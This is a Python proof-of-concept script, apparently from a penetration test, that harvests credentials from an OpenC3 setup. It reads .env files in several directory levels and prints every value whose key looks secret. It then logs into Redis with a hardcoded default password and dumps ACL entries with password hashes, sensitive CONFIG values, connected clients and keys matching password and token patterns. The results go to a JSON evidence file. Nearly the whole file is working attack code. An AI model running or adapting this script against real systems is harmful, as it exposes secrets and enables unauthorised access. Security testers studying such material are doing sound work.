#!/usr/bin/env python3
"""
POC-05: Credential Harvesting from .env and Redis
POC-05: 從 .env 和 Redis 收集憑證

MITRE ATT&CK: T1552.001 (Credentials in Files)
"""

import redis
import json
import os
import argparse
from datetime import datetime

def create_output_dir(path):
    os.makedirs(path, exist_ok=True)

def log(msg, evidence_log):
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]
    line = "[{}] {}".format(ts, msg)
    print(line)
    evidence_log.append(line)

def main():
    parser = argparse.ArgumentParser(description="POC-05: Credential Harvesting")
    parser.add_argument("--redis-host", default="localhost")
    parser.add_argument("--redis-port", type=int, default=6379)
    parser.add_argument("--redis-password", default="openc3password")
    parser.add_argument("--redis-user", default="admin", help="Redis username (requires +@admin for ACL LIST, CONFIG GET)")
    parser.add_argument("--env-file", default=".env", help="Path to .env file")
    parser.add_argument("--output-dir", default="./poc_results")
    args = parser.parse_args()

    evidence_log = []
    evidence = {
        "poc_id": "POC-05",
        "poc_name": "Credential Harvesting",
        "mitre_attack": "T1552.001",
        "timestamp": datetime.now().isoformat(),
        "steps": [],
        "credentials_found": [],
        "success": False,
    }
    create_output_dir(args.output_dir)

    log("=" * 60, evidence_log)
    log("POC-05: 憑證收集 / Credential Harvesting", evidence_log)
    log("=" * 60, evidence_log)

    # Step 1: Harvest .env file
    log("\n[STEP 1] 搜尋 .env 檔案 / Searching for .env files...", evidence_log)
    env_paths = [
        args.env_file,
        "./.env",
        "../.env",
        "../../.env",
        os.path.expanduser("~/.env"),
    ]
    sensitive_keywords = ["PASSWORD", "SECRET", "KEY", "TOKEN", "PASS", "CRED", "AUTH"]

    for env_path in env_paths:
        if os.path.exists(env_path):
            log("[FOUND] .env file at: {}".format(os.path.abspath(env_path)), evidence_log)
            try:
                with open(env_path, "r") as f:
                    for line in f:
                        line = line.strip()
                        if "=" in line and not line.startswith("#"):
                            key, _, value = line.partition("=")
                            key = key.strip()
                            value = value.strip().strip('"').strip("'")
                            is_sensitive = any(kw in key.upper() for kw in sensitive_keywords)
                            if is_sensitive and value:
                                log("[CREDENTIAL] {} = {}".format(key, value), evidence_log)
                                evidence["credentials_found"].append({
                                    "source": ".env ({})".format(env_path),
                                    "key": key,
                                    "value": value,
                                })
                evidence["steps"].append({
                    "step": 1, "action": "Parse .env",
                    "result": "SUCCESS",
                    "file": os.path.abspath(env_path),
                })
                if evidence["credentials_found"]:
                    evidence["success"] = True
            except Exception as e:
                log("[FAIL] Cannot read {}: {}".format(env_path, e), evidence_log)

    if not evidence["credentials_found"]:
        log("[INFO] No .env credentials found via file paths", evidence_log)

    # Step 2: Harvest from Redis CONFIG
    log("\n[STEP 2] 從 Redis 收集憑證 / Harvesting from Redis...", evidence_log)
    try:
        r = redis.Redis(host=args.redis_host, port=args.redis_port,
                       username=args.redis_user, password=args.redis_password, decode_responses=True, socket_timeout=5)
        # admin 用戶可能無法 PING（OpenC3 ACL 限制），fallback 到 ACL WHOAMI
        try:
            r.ping()
        except redis.exceptions.NoPermissionError:
            log("[INFO] PING denied, trying ACL WHOAMI fallback...", evidence_log)
            try:
                r.acl_whoami()
            except Exception:
                r.config_get("dir")
        log("[SUCCESS] Connected to Redis as '{}'".format(args.redis_user), evidence_log)

        # Dump ACL info
        log("\n[STEP 2a] ACL 資訊 / ACL info...", evidence_log)
        try:
            acl_list = r.execute_command("ACL", "LIST")
            log("[SUCCESS] ACL LIST ({} entries):".format(len(acl_list)), evidence_log)
            for entry in acl_list:
                log("  {}".format(entry), evidence_log)
                # Extract hash if present
                if "#" in entry:
                    evidence["credentials_found"].append({
                        "source": "Redis ACL",
                        "key": "acl_entry",
                        "value": entry,
                    })
            evidence["steps"].append({
                "step": "2a", "action": "ACL LIST",
                "result": "SUCCESS", "entries": len(acl_list),
            })
        except Exception as e:
            log("[INFO] ACL LIST: {}".format(e), evidence_log)

        # Dump Redis config for sensitive settings
        log("\n[STEP 2b] Redis CONFIG 敏感設定 / Sensitive config...", evidence_log)
        try:
            config_all = r.config_get("*")
            sensitive_configs = {}
            for k, v in config_all.items():
                if any(kw in k.lower() for kw in ["pass", "auth", "secret", "requirepass"]):
                    sensitive_configs[k] = v
                    log("[CREDENTIAL] Redis CONFIG: {} = {}".format(k, v), evidence_log)
                    evidence["credentials_found"].append({
                        "source": "Redis CONFIG",
                        "key": k,
                        "value": v,
                    })
            evidence["steps"].append({
                "step": "2b", "action": "Redis CONFIG dump",
                "result": "SUCCESS",
                "sensitive_keys": list(sensitive_configs.keys()),
            })
        except Exception as e:
            log("[INFO] CONFIG dump: {}".format(e), evidence_log)

        # Dump Redis CLIENT LIST
        log("\n[STEP 2c] Redis 連線清單 / Client list...", evidence_log)
        try:
            clients = r.client_list()
            log("[SUCCESS] {} connected clients:".format(len(clients)), evidence_log)
            for c in clients[:10]:
                log("  addr={} name={} user={} cmd={}".format(
                    c.get("addr", "?"), c.get("name", "?"),
                    c.get("user", "?"), c.get("cmd", "?")), evidence_log)
            evidence["steps"].append({
                "step": "2c", "action": "CLIENT LIST",
                "result": "SUCCESS", "clients": len(clients),
            })
        except Exception as e:
            log("[INFO] CLIENT LIST: {}".format(e), evidence_log)

        # Search for credentials in Redis keys
        log("\n[STEP 2d] 搜尋 Redis keys 中的憑證 / Searching keys...", evidence_log)
        cred_keys = []
        for pattern in ["*password*", "*secret*", "*token*", "*credential*", "*auth*", "*api_key*"]:
            for key in r.scan_iter(match=pattern, count=100):
                val = r.get(key)
                if val:
                    cred_keys.append({"key": key, "value": val[:100]})
                    log("[FOUND] Key '{}' = '{}'".format(key, val[:50]), evidence_log)

        evidence["steps"].append({
            "step": "2d", "action": "Key search",
            "result": "SUCCESS",
            "credential_keys_found": len(cred_keys),
        })

        if evidence["credentials_found"]:
            evidence["success"] = True

        r.close()
    except Exception as e:
        log("[FAIL] Redis connection: {}".format(e), evidence_log)
        evidence["steps"].append({"step": 2, "result": "FAIL", "error": str(e)})

    # Summary
    log("\n" + "=" * 60, evidence_log)
    log("[RESULT] 共發現 {} 個憑證".format(len(evidence["credentials_found"])), evidence_log)
    log("[RESULT] {} credentials found".format(len(evidence["credentials_found"])), evidence_log)
    for cred in evidence["credentials_found"]:
        log("  [{source}] {key} = {value}".format(**cred), evidence_log)
    if evidence["success"]:
        log("[RESULT] POC-05 成功 / SUCCESS", evidence_log)
    log("=" * 60, evidence_log)

    evidence["log"] = evidence_log
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    filepath = os.path.join(args.output_dir, "poc_05_result_{}.json".format(ts))
    with open(filepath, "w") as f:
        json.dump(evidence, f, indent=2, ensure_ascii=False)
    print("\n[EVIDENCE] 結果已儲存: {}".format(filepath))

if __name__ == "__main__":
    main()
